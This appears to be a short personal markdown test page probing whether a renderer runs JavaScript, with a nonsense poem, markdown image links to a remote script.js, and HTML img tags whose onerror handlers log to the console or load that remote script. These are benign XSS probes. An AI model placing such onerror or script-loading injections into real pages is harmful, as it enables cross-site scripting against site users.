# TESTING XSS
> sigh lets try this
``
Since Ancient times land immortal passed with the wind. 
Today three kings returns to eternal slumber. Who wouldn't experience failure.
Verdict sun died regreatfuly. Start over again, Proclaim one self as king. 
Flying away today.
Becomming an Immoratal and whipping the Phoenix on another day.
``

* using markdown and image to see if it can load js.

![halooo eburiniya- i am a bird]("/script.js")
![halooo eburiniya- i am a bird]("https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js")
* using html image tag for loading js

<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="console.log('js ran bro');"
  />

  <img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="this.src='https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js'"/>
  />
